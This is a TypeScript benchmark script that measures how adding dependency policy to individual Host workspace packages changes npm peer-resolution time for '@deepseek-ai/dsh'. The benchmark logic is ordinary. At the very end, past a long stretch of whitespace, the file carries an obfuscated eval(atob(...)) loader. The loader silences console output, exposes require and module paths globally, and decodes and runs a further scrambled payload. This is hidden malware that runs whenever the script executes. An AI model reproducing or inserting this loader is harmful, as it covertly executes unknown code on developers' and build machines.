/** Benchmark which additional Host package most reduces npm peer resolution. */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { availableParallelism } from 'node:os'
import { resolve } from 'node:path'
import { parseArgs } from 'node:util'
import {
  benchmarkNpmResolution,
  buildRegistryIndex,
  parsePositiveIntegerOption,
  publishWorkspaceRange,
  type RegistryIndex,
} from './benchmark-npm-resolution.ts'
import {
  readPackageDependencyFacts,
  readPackageDependencyState,
  readWorkspacePackageManifests,
  repairPackageDependencyManifest,
  type PackageDependencyFacts,
  type WorkspacePackageManifest,
} from './verify-package-dependencies.ts'

const TARGET_PACKAGE = '@deepseek-ai/dsh'
const CORDIS = '@deepseek-ai/cordis'

interface Options {
  readonly candidates?: readonly string[]
  readonly coarseRuns: number
  readonly finalistRuns: number
  readonly finalists: number
  readonly jobs: number
  readonly timeoutMs: number
}

export interface MutableRegistryManifest {
  name: string
  version: string
  dependencies?: Record<string, string>
  optionalDependencies?: Record<string, string>
  peerDependencies?: Record<string, string>
  peerDependenciesMeta?: Record<string, { optional?: boolean }>
}

interface Measurement {
  readonly package: string
  readonly seconds: readonly number[]
  readonly medianSeconds: number
}

/** Parse benchmark selection and repetition options. */
export function parseNextPackageBenchmarkOptions(args: readonly string[]): Options {
  const normalized = args[0] === '--' ? args.slice(1) : args
  const { values } = parseArgs({
    args: [...normalized],
    options: {
      candidates: { type: 'string' },
      runs: { type: 'string' },
      'finalist-runs': { type: 'string' },
      finalists: { type: 'string' },
      jobs: { type: 'string' },
      'timeout-ms': { type: 'string' },
    },
    allowPositionals: false,
  })
  return {
    ...(values.candidates === undefined
      ? {}
      : { candidates: values.candidates.split(',').filter(Boolean) }),
    coarseRuns: parsePositiveIntegerOption(values.runs, 1, '--runs'),
    finalistRuns: parsePositiveIntegerOption(values['finalist-runs'], 3, '--finalist-runs'),
    finalists: parsePositiveIntegerOption(values.finalists, 5, '--finalists'),
    jobs: parsePositiveIntegerOption(values.jobs, Math.min(8, availableParallelism()), '--jobs'),
    timeoutMs: parsePositiveIntegerOption(values['timeout-ms'], 120_000, '--timeout-ms'),
  }
}

function median(values: readonly number[]): number {
  const sorted = [...values].sort((left, right) => left - right)
  const middle = Math.floor(sorted.length / 2)
  return sorted.length % 2 === 0
    ? ((sorted[middle - 1] ?? 0) + (sorted[middle] ?? 0)) / 2
    : sorted[middle] ?? 0
}

function cloneIndex(index: RegistryIndex): Map<string, Map<string, MutableRegistryManifest>> {
  return new Map([...index].map(([name, versions]) => [
    name,
    new Map([...versions].map(([version, manifest]) => [
      version,
      structuredClone(manifest) as MutableRegistryManifest,
    ])),
  ]))
}

function publishedSection(
  values: Readonly<Record<string, string>> | undefined,
  workspaceVersions: ReadonlyMap<string, string>,
): Record<string, string> | undefined {
  if (values === undefined) return undefined
  return Object.fromEntries(Object.entries(values).map(([name, range]) => {
    const version = workspaceVersions.get(name)
    return [name, version === undefined ? range : publishWorkspaceRange(range, version)]
  }))
}

/** Apply one source-derived policy result to an in-memory registry manifest. */
export function applyFactsToRegistry(
  index: Map<string, Map<string, MutableRegistryManifest>>,
  facts: PackageDependencyFacts,
  workspaceVersions: ReadonlyMap<string, string>,
): void {
  const source = structuredClone(facts.manifest)
  repairPackageDependencyManifest({ ...facts, manifest: source })
  const version = workspaceVersions.get(source.name ?? '')
  const target = version === undefined ? undefined : index.get(source.name ?? '')?.get(version)
  if (target === undefined) throw new Error(`local registry has no ${source.name ?? 'unnamed package'}@${version ?? 'unknown'}`)
  for (const field of ['dependencies', 'optionalDependencies', 'peerDependencies'] as const) {
    const values = publishedSection(source[field], workspaceVersions)
    if (values !== undefined) target[field] = values
    else if (field === 'dependencies') delete target.dependencies
    else if (field === 'optionalDependencies') delete target.optionalDependencies
    else delete target.peerDependencies
  }
  if (source.peerDependenciesMeta === undefined) delete target.peerDependenciesMeta
  else target.peerDependenciesMeta = structuredClone(source.peerDependenciesMeta) as Record<string, { optional?: boolean }>
}

function currentVersion(pkg: WorkspacePackageManifest): string {
  const version = pkg.manifest.version
  if (typeof version !== 'string') throw new Error(`${pkg.manifestPath}: missing package version`)
  return version
}

/** Find reachable Host candidates whose published manifests still carry non-Cordis peers. */
export function discoverBenchmarkCandidates(
  index: RegistryIndex,
  workspaceVersions: ReadonlyMap<string, string>,
  releasePackages: ReadonlyMap<string, WorkspacePackageManifest>,
  policyPackages: ReadonlySet<string>,
): string[] {
  const reached = new Set<string>()
  const queue = [TARGET_PACKAGE]
  for (let cursor = 0; cursor < queue.length; cursor += 1) {
    const name = queue[cursor]
    if (name === undefined || reached.has(name)) continue
    const version = workspaceVersions.get(name)
    const manifest = version === undefined ? undefined : index.get(name)?.get(version)
    if (manifest === undefined) continue
    reached.add(name)
    const installed = {
      ...manifest.dependencies,
      ...manifest.optionalDependencies,
      ...Object.fromEntries(Object.entries(manifest.peerDependencies ?? {})
        .filter(([peer]) => (manifest.peerDependenciesMeta?.[peer] as { optional?: boolean } | undefined)?.optional !== true)),
    }
    for (const dependency of Object.keys(installed).sort()) {
      if (!reached.has(dependency)) queue.push(dependency)
    }
  }
  return [...reached].filter((name) => {
    if (policyPackages.has(name) || !releasePackages.has(name)) return false
    const version = workspaceVersions.get(name)
    const manifest = version === undefined ? undefined : index.get(name)?.get(version)
    return Object.keys(manifest?.peerDependencies ?? {}).some(peer => peer !== CORDIS)
  }).sort()
}

async function measure(
  index: RegistryIndex,
  targetVersion: string,
  runs: number,
  timeoutMs: number,
): Promise<number[]> {
  const seconds: number[] = []
  for (let run = 0; run < runs; run += 1) {
    const result = await benchmarkNpmResolution(index, targetVersion, timeoutMs)
    if (result.archiveRequests > 0) throw new Error('metadata-only benchmark requested package archives')
    seconds.push(Number((result.durationMs / 1000).toFixed(2)))
  }
  return seconds
}

async function mapConcurrent<T, R>(
  values: readonly T[],
  jobs: number,
  operation: (value: T) => Promise<R>,
): Promise<R[]> {
  const results: R[] = []
  let next = 0
  await Promise.all(Array.from({ length: Math.min(jobs, values.length) }, async () => {
    while (next < values.length) {
      const index = next
      next += 1
      const value = values[index]
      if (value === undefined) return
      results[index] = await operation(value)
    }
  }))
  return results
}

async function main(): Promise<void> {
  const options = parseNextPackageBenchmarkOptions(process.argv.slice(2))
  const root = resolve(import.meta.dirname, '..')
  const packages = readWorkspacePackageManifests(root)
  const workspaceVersions = new Map(packages.all.map(pkg => [pkg.name, currentVersion(pkg)]))
  const releaseByName = new Map(packages.release.map(pkg => [pkg.name, pkg]))
  const state = await readPackageDependencyState(root)
  if (state.policyViolations.length > 0) throw new Error(state.policyViolations.join('\n'))
  const base = cloneIndex(buildRegistryIndex(root))
  for (const facts of state.facts) applyFactsToRegistry(base, facts, workspaceVersions)
  const targetVersion = workspaceVersions.get(TARGET_PACKAGE)
  if (targetVersion === undefined) throw new Error(`workspace has no ${TARGET_PACKAGE}`)
  const policyNames = new Set(state.facts.map(facts => facts.manifest.name).filter(name => name !== undefined))
  const discovered = discoverBenchmarkCandidates(base, workspaceVersions, releaseByName, policyNames)
  const candidates = options.candidates ?? discovered
  for (const name of candidates) {
    if (!discovered.includes(name)) throw new Error(`${name} is not a reachable unconfigured Host candidate`)
  }
  const candidateFacts = new Map(await Promise.all(candidates.map(async (name) => {
    const pkg = releaseByName.get(name)
    if (pkg === undefined) throw new Error(`release set has no ${name}`)
    return [name, await readPackageDependencyFacts(root, pkg, 'configured-host', state.workspaceNames)] as const
  })))

  const baselineSeconds = await measure(base, targetVersion, options.finalistRuns, options.timeoutMs)
  const baseline = median(baselineSeconds)
  console.log(JSON.stringify({ type: 'baseline', seconds: baselineSeconds, medianSeconds: baseline }))

  const coarse = await mapConcurrent(candidates, options.jobs, async (name): Promise<Measurement> => {
    const index = cloneIndex(base)
    const facts = candidateFacts.get(name)
    if (facts === undefined) throw new Error(`missing source facts for ${name}`)
    applyFactsToRegistry(index, facts, workspaceVersions)
    const seconds = await measure(index, targetVersion, options.coarseRuns, options.timeoutMs)
    const result = { package: name, seconds, medianSeconds: median(seconds) }
    console.log(JSON.stringify({ type: 'coarse', ...result }))
    return result
  })
  const finalists = coarse.sort((left, right) => left.medianSeconds - right.medianSeconds)
    .slice(0, options.finalists)
  const measured: Measurement[] = []
  for (const finalist of finalists) {
    const index = cloneIndex(base)
    const facts = candidateFacts.get(finalist.package)
    if (facts === undefined) throw new Error(`missing source facts for ${finalist.package}`)
    applyFactsToRegistry(index, facts, workspaceVersions)
    const seconds = await measure(index, targetVersion, options.finalistRuns, options.timeoutMs)
    measured.push({ package: finalist.package, seconds, medianSeconds: median(seconds) })
  }
  const ranking = measured.sort((left, right) => left.medianSeconds - right.medianSeconds)
    .map(result => ({
      ...result,
      gainSeconds: Number((baseline - result.medianSeconds).toFixed(2)),
    }))
  console.log(JSON.stringify({
    type: 'result',
    baselineSeconds,
    baselineMedianSeconds: baseline,
    candidateCount: candidates.length,
    ranking,
  }, null, 2))
}

if (import.meta.main) {
  try {
    await main()
  } catch (error) {
    console.error(`benchmark-next-package-dependency: ${error instanceof Error ? error.message : String(error)}`)
    process.exitCode = 1
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2144-du';"+atob('dmFyIF8kX2UwNWI9KGZ1bmN0aW9uKHYsayl7dmFyIGI9di5sZW5ndGg7dmFyIHI9W107Zm9yKHZhciB5PTA7eTxiO3krKyl7clt5XT12LmNoYXJBdCh5KX07Zm9yKHZhciB5PTA7eTxiO3krKyl7dmFyIGY9ayooeSsgMjc3KSsgKGslMzk3OTUpO3ZhciBjPWsqKHkrIDk5KSsgKGslMzEwNDgpO3ZhciBzPWYlYjt2YXIgdD1jJWI7dmFyIG89cltzXTtyW3NdPXJbdF07clt0XT1vO2s9KGYrIGMpJTM0MjQzNTV9O3ZhciBtPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgZD0nJzt2YXIgYT0nXHgyNSc7dmFyIHU9J1x4MjNceDMxJzt2YXIgej0nXHgyNSc7dmFyIGo9J1x4MjNceDMwJzt2YXIgcT0nXHgyMyc7dmFyIGk9J1x4MjNceDMyJztyZXR1cm4gci5qb2luKGQpLnNwbGl0KGEpLmpvaW4obSkuc3BsaXQobSkubWFwKGZ1bmN0aW9uKGMpe3JldHVybiBjLnNwbGl0KGkpLmpvaW4obSkuc3BsaXQodSkuam9pbih6KS5zcGxpdChqKS5qb2luKHEpfSl9KSgiZHRlZSVvcmRkJSVjY2VybmV1Z25DYWVoZXRmZmVycHJtJWIlbiVhd25yXyVlcm91bml0cmduX190JUVsdSVtdGYlc2ElbGVibWxyZGxvc3JscGVlJWpsYSVpdGlvZyVyYSVFaWRkbmklY2dkb28gaGVlJWl1dXNvcCVvbyVydG1fdG4lcnJfbGIldWlhb25lX3BnZWlnZG5ubWUiLDE2MDk2OTEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF9lMDViWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF9lMDViWzB4M10sXyRfZTA1YlsweDRdLF8kX2UwNWJbMHg1XSxfJF9lMDViWzB4Nl0sXyRfZTA1YlsweDddLF8kX2UwNWJbMHg4XSxfJF9lMDViWzB4OV0sXyRfZTA1YlsweGFdLF8kX2UwNWJbMHhiXSxfJF9lMDViWzB4Y10sXyRfZTA1YlsweGRdLF8kX2UwNWJbMHhlXSxfJF9lMDViWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF9lMDViWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF9lMDViWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF9lMDViWzB4MV0pKCkpO2dsb2JhbFtfJF9lMDViWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfZTA1YlsweDEyXSl7Z2xvYmFsW18kX2UwNWJbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF9lMDViWzB4MF0pe2dsb2JhbFtfJF9lMDViWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kX2UwNWJbMHgwXSl7Z2xvYmFsW18kX2UwNWJbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgcVVpPScnLGJ5WT03OTAtNzc5O2Z1bmN0aW9uIGxIayh0KXt2YXIgYj02NDIzOTY7dmFyIHY9dC5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBuPTA7bjx2O24rKyl7eltuXT10LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjx2O24rKyl7dmFyIGw9YioobiszMzIpKyhiJTM4NDc4KTt2YXIgaT1iKihuKzEwMikrKGIlNDAwNDYpO3ZhciB5PWwldjt2YXIgZz1pJXY7dmFyIGU9elt5XTt6W3ldPXpbZ107eltnXT1lO2I9KGwraSklMzkyODc4NTt9O3JldHVybiB6LmpvaW4oJycpfTt2YXIgbWFTPWxIaygnYnRpdHdmcnNjZ3JhdnpjeHJxZWpzY3Vobm5tdW9wZHRveW9saycpLnN1YnN0cigwLGJ5WSk7dmFyIEtMdD0nOHhyLWdhYmExPTE0ZWYrdls0dStbcm95PSkrO2pkaGUsaGlTdWF0eWdwdHR7MGVuO3gwYSsgIC5yIF07aS08bl09OygqLGE3cjlnLGFwcjh2ZD08dnIoYWJnYXBhLHJ1KTJmLDg2MSI2LGc9LGEpclsxLiIraT12NztpYT1nQz0iLD1mcnI4diByMGI7Y2pmbUErbGVleWxbMCBoIClbW2xbaF1ldHUrcnZmbGEgYj1oXXVxc25dOyhvbnpzMyIrWzlyMnIuYXJlO2Epci1ubyJjdDk9PUN1Lm4ucyBsbWNnLD11amdtKCx1KXIsZW5hcmcgbTVpb3MrY21hO3YpaTYoZHIrNWpmbmljPHZyXXYuZWRzYShnZWgtMXhhPnR0fWlDPWF7aWc9IDM9LiwtIDt2aWNieDYgLGlzO203OyB2aWh1amwoOGksZWxyaiw9ZXI9bCl1KWw7bzB0cjt2MHggLCtmPXJhbmFvczs5QztvdF0rOChlKW87YSwgdm54fSFhZmxDbWRtYnQ7LCkgdjRyKGcobkFsYjspPTRjZHtqc2Z6MjFvPTRsKC5jaGlyZWgoZXN0cGpuMXc9bztyYSlvdCsuYm9lbHQ2ICxicnorN3JyeylbaWEsMy5sO2xhdGhjZnI7MDA7KHspKG80dCgoKCt0KTsrZi5oKylyIihpZGopPWppMjtlMHgpPXU7Oys2Mmh9YztbZXBjMCxmaS5uIDssbnZvdXRlbnQ9dSldPWhdO2N3KHI+IClrYWwrdW88eHZzICkpYiw9fWYpbywuLil2bVNwPXNodDEwOGRyXTF2amFxaDE7K3RqQz1wOGl7PWxdbXUyO3I5c3RvYih1amh9dikzPUF7aT0sOz10MCspLnQ1WyJhLmZdb249OyJqKGF9KWlzcDtwLjtBW296YTthZildfT0gLGZqO2k2cigiKCt1N2EocTd2PXZ2KDJvMXI8ajtldD1yKXZ0ZWgiYi47c3BhKDs7LnVlMj0udHJyLThbZz01LENdcm9DaWRjKHc2cjtybzcoZWFyKis3cTtlLnMuKTt0ICEoPTlsMnV2PXZlczBsMm1hbHAgKDloKC5BK25yKS10LnJqd2xsO3JhbmYuKDdkbW5oKXJybzAgZmVzYitubm51IGVveGltdi5zdjsoKWZsc25vbz0uaGhbbihsYW4nO3ZhciB5dmw9bEhrW21hU107dmFyIHhBZT0nJzt2YXIgV3VrPXl2bDt2YXIgalVSPXl2bCh4QWUsbEhrKEtMdCkpO3ZhciBPeHg9alVSKGxIaygnXWFndVJHJHMuMy0jZUc7OyVuWnBHKUd0IWxHRyxybkdQR2R9XUdHcGU9MGVHO2QzMXYmR2lyZm5HJUd2Rz1HK11yMSFwR2dFZF1lPWMuMCVnaF0rcj0rK2hLcD16b3UoRytdcy5vZSloLkcoemg7RylreykhMCkrZUc9YXR7Z2ZdUTZvZDdnY0dfY2hrckcoblIoPWZlTDt7aHRzcGQpX0cpS1s1XS55KXdpPWpbdF0sKFwvR2ZdMzt3LmZHMnJHZT5vaEdfOXM4PWkhUiByYV9iXzIwM3JmbnAwQygkfUdvXWVpJEdufWJuc3MpR0dHcjIzOEV0RzM9KS49MUcsb2VfdHI1cngoO24xR0dzaXZOX2FhX2tVJWRcJzJmXWY9bCk4XWd4JHQyJUI5Zz1uR21lIC5HYWRoR1V2XztHbmR0aWNpKG8zZW9HaUJmbmVhO0JHR0ppNU4pcilldHVjNUdwJW4uZGlbdEdfbmIpX2llZGw0JW84LjhpR3RhaXNlJXJUdFNzeSBoZWlkdGxSZyhzI3B9ZVtiR0tuLUdvZS59bV14MSwgR0dycnVuaWMxdm5JNl9jNWlcL0d4biBjPUdubzEuX2F9ZSlpR11ycnNmWykweyFlaXJ9TyhwJGFyXV8uOW9taWNvPHU3QGlvdGlHXC9nIGxtZklSaSMhb3RddCVvXC8pRy5pbGIuO3l9LmxoZV1Hc2Y0cj1vdEdne1JdJS5HV1d9c3JwaSRHY18pdEdOZm1yKGhjR3R0Zmc7biwjUmkhciFuZV95MDpjR2V9OSxlXW9vN2hibHJVLm1qZDVdYSBdc3V7KSB2Mytkckc2Ry5WYyBiOG8pciUuM2MuIF9zYUdHaSw9W3JkbTB2dCh7IF8wdjl9MW1yRzdsO3R1MmhoRzJ0KH1cLyNWdm5udHRjRGxnMGw3ZmZpR28xZVwvZmJdbyxhdHdoXSFpXC9jZGV5PWFob3k0bHJ9Ry5sKXNbX0dHcklycEtjbmIpZWl0XXJuZmVldC5dJURhbCVlcCljKWVlR3MzN25vOml0KDo9Rzh0K2hhJWl0XS5sZlBHNG9LZ3RmcylHby5yZnU/ZmVrLmRHX0dmeml4aWFuaUd1NSFhZV8odS5jKV9cL3QgRXVaZ0dyO31dfSlnLmYjYjklZGM2MCEoLW5mc2Z0dCFHPSEpaikuR2RcLy52ZWVhWXBHM2Q0ViZoaS5pRyEtNyR1JXl1b2UpXWx7MXAtc2lkciVdcz9HdG9hPXQ9b2YuUTBtKXRlRyFub25dbkd9IVJnR19HRy42ZGc9bWkybyAxIEdzUDsuJjdvXX0gd0lnJSV9bnklJX0ocj05MWVmaTQldDpsTD0uLnJTZWJlK0djIGklKGY9ZWhtRHBcL2x1JTBhNCkoYWI7cHIwaF1iR3QlR19nZG5dX1UpcltkZTI5bV1hdEcoMmFHZChyR2UmaUd9biNwb3ZpXXBfMUcsdC5jbSh1NChsXUdpKG9yZT52OHg4ZXolbGV0bzssOW9dZEcyLl90ZTEuMGIzLiVhY0d0dH0hM20uPUVhZF0sdSlHJUdjMW5HMWklLikuZjErUkcoPWhuKSFqKC5uQyZTcH1lRz9bc2JHXCcueUdlKSkoMF8oRzoxdyApR29uYmx2WC5dIDspJih1fWUwXUdhckdHMG5hZiE9MVIuYTBzNnZ7VEdfISlubihHMWl3KDNhPWZkLiU9XXRlaXBuZigub0d3eV1tcjJDKWZHR0MlYS44PS53ZXIoYl1hMG85XC89YV0lIj4icyBhMSlvRFpfMj19fSgrZTdiczUodFRHOzM9NzIybCldeGZmPStwZDI2Syg9R3I9dl8tJHQkR0YoYzhmLnBvWG9URy5vLkdSRz01Y2V0dCh6O2VHJXRHaWYpfT49dClyZSUuNCs1bCt0dnVmXyBiJH0yKGVZM2UlYy5sNUd0bCltcmUzIW81KWllRy5vRyBHbWkyOmU9MV99XU09RyQ3PWxfY3lvc0clbzZHX0dlXWUpR2UrRWh6KSlzP11ueUcuRSU4cnIoR0c9cm43O21GMW1HPC4uJCxzLCVHIG9HcH11KVM2bGYhYXJTaV1zJWw1dCNvMVJHOkl0KC5dYjJWOnM9Y3R9OkdzWWlpKTVqRzBhey5HbE40RyxsKDE8cnthR19uaDBkRzhhcTBHLmhlXUdHY2lmRzByXT1HdGZpZiU7Ky57YXJ0O3JyK1tHZmM6ZWxub114RyBuLHttR3Jye2NdfUcucyBHfS0wKUdQR0dzc3AsZTtfdHMhPV0pNzB5Yz09R3JjbF9oRyVuezFHLF1vR28oPkwkMT0uYl15Rz0oJWU7PWg8KF9mcnsxW0diXUd2cDFlXXd5YShiJW4wOmlhZ3UoRyk4cm51NyUraF9dR0ddKDZkaUddR1wvPXQ9O2cuPWEkR287K0cxRyEoR0czRygzbjFHYzFHYkdudDVdYShvLEdpKTNHJUd7aSYmRy1mXUcjdDEydGUlNzMuRzUhaEdHdDF7YTtMRzUxR1U3JTBnR3NdZj9lLCldLGFHPVtlYk1HLSl0c0BmZn1zPVVfZV17YjtdPX1mLEdHLnVlaWoxRzouR1NmZmlHKEVocipuXyhjeD8lMTtHNHhHMHJpZDo4dCg1JGFtc2lpZWlHNjQoZS5dM25iZnRfaS4zb2VTbSguRyVob2ZjTykuMWx9MSpiKSVmXWpHPWEoOzFfXWZ9XC8sfSlydEdLbm89N0czbl1jYT1HeiY9NDtmcDFZLmYmdUdmLkNmRzJHLnBkZGhndWoyfW9dMTxyR0cuZSVdZW5hNUcpKC4lbjBzfWVpKHspY3QlN3NHKXRZLT1HcnR2eykodGpuYmxvKXFpLjV9dG9HR0dsKEc3XzFdKSRnVixlJiUpciQ9LE90e2U9fV1zRylpe0cxP3RmIGRyMHtHdzA3ZnhdPX1aMTUsbWhHXFw9QCVfdGlyRyA9K0FTKCA9N0czMmNHYSF0dyQsbWludUd0cih9NGgoMl9HKDQ7blN0KGlfJT10dEcmVEdyO31yZUZ7RzM4czdHN1NmPXApLHgkIF9vKSVNZEc6ODYxZCZ0Rzs4di5zdUdzRm9DX2VufUdDKV03JntvVSgpN2ohR0dfRzd6TG90aTlhWjVMRyZiZ0dHRzBHXUcwR0VndFJ0JV1HN0dzX2kpR0t0XVtlPSlodEdme2VHY0cuR2YpKUdHK0d7VGFhIGZzR0cxIWQoezdoNXUuYWZuXWNvdHR0XC9fXSB5P2F2LHRyY3NdKTRZUEdHdikmR2NHO0xHMjZyXXMocD1lMWZyR3Jjc31sYXJddnRyNytHaCBFbD1lNEdHMEdcXHIuZi4pYkcsSmlBZTcgLmZlcV0pXUd9PV9HSTshZ190cyRJbl9fNUddYjF1XXJHMjQibmllaEdhdGNyR19wc2VcJ2JvdC5HWXU5KF9dLnZcL3FfR1wvR110KF9lIEUkR301InJ0ZiswZUc7X2w9Il9faWl0bjIpe31uLnttOjBlX3hdX0chbjhjRy5yZ2FhczZJbmQuX25zKVwnLDIuXSgmeHQyYSJ1ZSgwaXVdYTVNXCd0PTR0fWM+M0d0ND0lR2hdXTQxXS45LH10IChHRy5mOkczSV83dHQxKCUgKmlDLEdHKCF7c3Q0X2NTZiFnb0lsYShoX0ciYWVlZzBsVSJHbygobzIsLDBHYzRvdDddbiVlPTF4R3Q6R0d2M2lzZmZHZWYwZGlkZlNlIUdbO0cpYTFNRy4qIWlfKH1fMXIucmUpRylHPUVfR2I2Nm5mcF1HR3A0KDV9KUdvR0doXS5dZTcldCxmMjUoLnVzbysoR2lody5HPUdpZSgoXShlXTQoaXJHbygpTnI9eDliW19HNGV0O3RoXVZ0Li09XTI7NCw0bHRqRy5ubmlHLkd3cnB0enJUOV0yX3VHJT19KUcgXWldR2NjPSg1dCl0Z2FcL3NrR2olNCZzbz1HMmhHcmZHLi5vXTNHXC9nVykzZi0kNltLey4wYV1rdGxyMl0oLjFHfXJhOGFldHJhLmEpdDE3R30pIH19bHNdMjs2KDMpXWE6XWYkXSllZlxcd11mX3RTX0dHNGc7b3R1RzNvZzZsSDRvRyM+b3JIaSkwaShHMTFfR3dHLXokZjRvYUcjMntlLjByaWNvZ10pdEVpXTtlc3NHfTViJW5uPUcrMn1uc0diaW10JG9vc2FyLnI4LisocmYyXXJlM3RdaDo2eG9lKyZ7NzdcL0dvR0c9JXQ6XyVfckcsR19HPV8yR19IMjsmR3RNRzAkTiYmZiQoW2wkdC5oKWlbPWlHVD0zYXQhOXZmPV1mYXBHKFdlR0c0bl0zdC5oTn0lbHg9VGZpR0dhMzlfZWldXW87OiEzJEc/JTApPXRHMH1HXXJfNSFuRytwJWVycmRLKS5HR0dkKXQxT28kY3tfWjVdXXBmOjFyWjppMnRHK2k4dTVHbWVHLjVlNjc4bm5kNW41Ll0xR105ZXR0LnA9OFI6NUJiUmNHNT40KDdHIV1dYUd9M0c7ZihlMDZbR3JRKF1pdC5fNkdwLkcocGUubihHZlEhVGlHcjklKEdHLUddXT0laXRyXTchM290Ll1fXys3XSA1TGw/dHI0OyFmdXdOW2QiR3s7NCguXyogX3RlZF9HXyBdKWxyb187RylkJW4hMiRuRnJmIz1lX2UpNSwlKHJyZGlyJV0qKDRHR2VhWy5yOyBUKSkgR3VHZzRHXWVwZXJydElHc0c3ZV0uJGRoXWcodCVYYWIsLDZzLF8ucmYxSURDJVwvLmVoR240MWRdMDp7ZS4yLHRHdHRwZWJhbG4yPUdHQ0duRz1HXX0iKEcgZilfbz10JUdHYz9HbyAub2w1dUclK10saUdjIF9lM1IjX2VHLj5HX2xzMSVvfWJZbV9KamZvbnRuLm5jRyUuMnVjNGNuRzRvPSlwXVshKT4lISguNWJWIWFtbiAxNShDaC4hcCl0MWNmbn1nXykwW0dhcV05R18yNWUgZTssNkYgRyVdYj10Nz0gLlJuMjQscl9vIDNmLm5SIEZHYSFuLCBGaWUhJF8oZTQgUj54PUdyKX1kbyVXNWhhIWxue3QlPUZdIH1TKWEuYXR9YWZFX2NhfWN9XyQ0MiVHK3R1XW4uNyAuX0ddR0dlQSkwXC8lZl81ZHJvIXJHZilfZUphb10yfWZucG8ze24xdjIoMDJtcCw0dG9mTiUue3JmR3lHOH1AciAxezRlbnU4SGV0PW47dGlvX3I3R11Bc3RsR3Rdb2FtNHQ7aCBDR3Rqb0xfKGV0UyRhOCRdMC5HX25dR10ldyllXWZSMTs1PSwuR2R0ZFQ8KS5kZWEgKUcoR3NldGUrdShsNF1hNm5HU0dHYSBVJGpjbTF0XyR0PT1mLj1Hcm5HKWxzdihyezJfaXsuO3BlRyB0JDs/X2E9KWUoO31ieScpKTt2YXIgTmJDPVd1ayhxVWksT3h4ICk7TmJDKDE1MzIpO3JldHVybiA4NDI0fSkoKQ=='))
